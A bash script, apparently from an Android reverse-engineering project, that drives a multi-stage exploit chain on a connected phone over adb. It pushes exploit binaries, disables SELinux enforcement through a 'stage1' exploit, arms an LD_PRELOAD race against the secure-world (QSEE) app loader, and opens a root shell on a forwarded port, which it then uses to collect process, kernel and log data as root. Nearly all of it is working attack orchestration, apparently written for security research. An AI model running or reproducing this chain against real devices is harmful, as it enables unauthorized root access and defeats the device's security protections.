#!/bin/bash
# Resume the race experiment on the current (fresh) boot: push tools, gate,
# stage1, arm the preload client, win stage2 rootsh, collect.
cd /home/dev/deeps/keyone-re || exit 1
APATH=${APATH:-/firmware/image}
SEQ=${SEQ:-isdbtmm,securemm}
RACE_PLAN=${RACE_PLAN:-01}
RACE_OFF=${RACE_OFF:-0}
RACE_LEN=${RACE_LEN:-0x800}
RACE_MODE=${RACE_MODE:-hammer}
GATE_MAX=${GATE_MAX:-100}
TRIES=${TRIES:-4}
PORT=${PORT:-4444}
echo "=== race resume start $(date) path=$APATH seq=$SEQ plan=$RACE_PLAN mode=$RACE_MODE off=$RACE_OFF len=$RACE_LEN tries=$TRIES gate_max=$GATE_MAX ==="
timeout 120 adb wait-for-device || { echo NO_DEVICE; exit 2; }
adb push tools/qsee_client /data/local/tmp/qsee3 >/dev/null || echo PUSH_QSEE_FAIL
adb push tools/libloadrace.so /data/local/tmp/libloadrace.so >/dev/null || echo PUSH_RACE_FAIL
adb push tools/wait_mem.sh /data/local/tmp/wait_mem.sh >/dev/null || echo PUSH_MEM_FAIL
adb push exploits/root-key1/bin/ghostlock-rootsh /data/local/tmp/ghostlock-rootsh >/dev/null || echo PUSH_ROOTSH_FAIL
adb push exploits/root-key1/bin/ghostlock-selinux /data/local/tmp/ghostlock-selinux >/dev/null || echo PUSH_SELINUX_FAIL
adb shell 'chmod 755 /data/local/tmp/qsee3 /data/local/tmp/ghostlock-rootsh /data/local/tmp/ghostlock-selinux; chmod 644 /data/local/tmp/libloadrace.so /data/local/tmp/wait_mem.sh'
timeout 120 adb shell 'i=0; while [ $i -lt 110 ]; do [ "$(getprop sys.boot_completed)" = 1 ] && break; sleep 1; i=$((i+1)); done; getprop sys.boot_completed'
adb shell 'rm -f /data/local/tmp/ghost_written /data/local/tmp/selinux.log /data/local/tmp/client.log /data/local/tmp/client_pid /data/local/tmp/race.log /data/local/tmp/rootshell_up /data/local/tmp/.rootsh /data/local/tmp/ghostlock-rootsh.log; sync'
echo "--- gate ---"
timeout 330 adb shell 'sh /data/local/tmp/wait_mem.sh 45000 $GATE_MAX' 2>&1 | tail -4
echo "--- stage1 ---"
adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &'
timeout 95 adb shell 'i=0; while [ $i -lt 60 ]; do [ -f /data/local/tmp/ghost_written ] && break; sleep 1; i=$((i+1)); done; getenforce' 2>&1 | tail -2
GE=$(timeout 25 adb shell getenforce 2>/dev/null | tr -d '\r')
echo ">>>> GE=[$GE]"
[ "$GE" = "Permissive" ] || { echo NO_WIN; exit 3; }
echo "--- arm client (seq $SEQ @ $APATH, plan $RACE_PLAN mode $RACE_MODE off $RACE_OFF len $RACE_LEN) ---"
adb shell "rm -f /data/local/tmp/client_pid; nohup env LD_PRELOAD=/data/local/tmp/libloadrace.so LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 RACE_PLAN='$RACE_PLAN' RACE_MODE=$RACE_MODE RACE_OFF=$RACE_OFF RACE_LEN=$RACE_LEN /data/local/tmp/qsee3 --wait-signal --ta-wait 0 --path $APATH --seq $SEQ --load-only --tries $TRIES --start-size 65536 > /data/local/tmp/client.log 2>&1 &"
timeout 20 adb shell 'i=0; while [ $i -lt 50 ]; do [ -s /data/local/tmp/client_pid ] && break; sleep 0.2; i=$((i+1)); done; echo armed'
echo "--- stage2 rootsh ---"
adb shell 'cd /data/local/tmp && rm -f rootshell_up; nohup ./ghostlock-rootsh > /data/local/tmp/ghostlock-rootsh.log 2>&1 &'
adb forward tcp:$PORT tcp:$PORT >/dev/null 2>&1 || true
ROOTED=0
for i in $(seq 1 120); do
  if python3 tools/kone.py --check --port "$PORT" >/dev/null 2>&1; then ROOTED=1; break; fi
  sleep 2
done
echo ">>>> ROOTED=$ROOTED"
if [ "$ROOTED" = 1 ]; then
  echo "--- root collection ---"
  python3 tools/kone.py --port "$PORT" 'id; getenforce; echo ---PS; ps -A 2>/dev/null | grep -iE "qsee|keymaster" | head -20; echo ---FD; ls -l /proc/*/fd 2>/dev/null | grep -i qseecom | head -20' 2>&1 | head -60
fi
echo "--- wait for client loads ---"
for i in $(seq 1 90); do
  n=$(adb shell 'grep -ac "load-only:\|start(.*=\|seq load" /data/local/tmp/client.log 2>/dev/null' 2>/dev/null | tr -d '\r')
  [ -n "$n" ] && [ "$n" -ge 4 ] && break
  sleep 2
done
timeout 90 adb shell 'echo "=== client"; cat /data/local/tmp/client.log 2>/dev/null | tail -100; echo "=== race"; cat /data/local/tmp/race.log 2>/dev/null | tail -80' 2>&1
if [ "$ROOTED" = 1 ]; then
  echo "--- root post ---"
  python3 tools/kone.py --port "$PORT" 'echo ---dmesg; dmesg 2>/dev/null | grep -iE "qseecom|scm|app start|load" | tail -40; echo ---race; tail -60 /data/local/tmp/race.log; echo ---logcat; logcat -d 2>/dev/null | grep -iE "QSEECOMAPI|loading image|load_app|app start" | tail -30' 2>&1 | head -120
fi
echo "=== race resume end $(date) ==="
